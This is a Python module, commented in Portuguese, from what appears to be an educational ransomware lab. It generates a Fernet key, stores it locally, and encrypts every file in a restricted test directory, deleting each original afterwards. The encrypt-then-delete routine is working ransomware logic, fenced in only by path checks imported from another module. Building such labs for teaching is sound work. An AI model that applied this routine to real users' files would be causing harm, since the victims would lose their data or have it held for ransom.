"""Criptografia de arquivos com Fernet (ransomware simulado, educacional).

Todas as operacoes sao restritas ao diretorio do laboratorio. A chave e gerada
localmente e armazenada em arquivo protegido dentro do laboratorio; nunca e
transmitida pela internet.
"""

from __future__ import annotations

from pathlib import Path

from cryptography.fernet import Fernet, InvalidToken

from .seguranca import (
    ARQUIVOS_TESTE_DIR,
    CHAVE_PATH,
    EXTENSAO_CRIPTOGRAFADO,
    garantir_diretorio_teste,
    lista_arquivos_validos,
    esta_criptografado,
    validar_caminho,
)


def gerar_chave() -> bytes:
    """Gera uma chave criptografica Fernet segura (aleatoria)."""
    return Fernet.generate_key()


def salvar_chave(chave: bytes) -> Path:
    """Salva a chave em arquivo local dentro do laboratorio.

    Nao envia a chave pela internet. O arquivo fica em ransomware/chave.secret.
    """
    validar_caminho(CHAVE_PATH)
    CHAVE_PATH.write_bytes(chave)
    return CHAVE_PATH


def carregar_chave() -> bytes:
    """Carrega a chave salva. Levanta FileNotFoundError se nao existir."""
    if not CHAVE_PATH.exists():
        raise FileNotFoundError(
            f"Chave criptografica nao encontrada em {CHAVE_PATH}. "
            "Gere a chave primeiro (opcao do menu)."
        )
    return CHAVE_PATH.read_bytes()


def _fernet(chave: bytes) -> Fernet:
    return Fernet(chave)


def criptografar_arquivo(caminho: Path, chave: bytes) -> Path:
    """Criptografa um unico arquivo e salva com extensao .criptografado.

    Nao criptografa arquivos que ja tenham a extensao de criptografado.
    Levanta ValueError se o caminho estiver fora do laboratorio.
    """
    caminho = validar_caminho(caminho)
    if not caminho.exists():
        raise FileNotFoundError(f"Arquivo nao encontrado: {caminho}")
    if esta_criptografado(caminho.name):
        raise ValueError(f"Arquivo ja esta criptografado: {caminho.name}")

    fernet = _fernet(chave)
    dados_originais = caminho.read_bytes()
    dados_criptografados = fernet.encrypt(dados_originais)

    caminho_cripto = caminho.with_name(caminho.name + EXTENSAO_CRIPTOGRAFADO)
    # Garante que o destino tambem esta dentro do laboratorio (sempre esta, pois deriva do caminho valido).
    validar_caminho(caminho_cripto)
    caminho_cripto.write_bytes(dados_criptografados)

    # Remove o original somente apos gravar com sucesso o criptografado.
    caminho.unlink()
    return caminho_cripto


def criptografar_todos(chave: bytes) -> list[Path]:
    """Criptografa todos os arquivos validos (nao criptografados) do diretorio de teste.

    Retorna a lista de arquivos criptografados.
    """
    garantir_diretorio_teste()
    alvos = lista_arquivos_validos()
    criptografados: list[Path] = []
    for arquivo in alvos:
        try:
            destino = criptografar_arquivo(arquivo, chave)
            criptografados.append(destino)
        except Exception as exc:  # pragma: no cover - tratamento defensivo
            print(f"[ERRO] Falha ao criptografar {arquivo.name}: {exc}")
    return criptografados
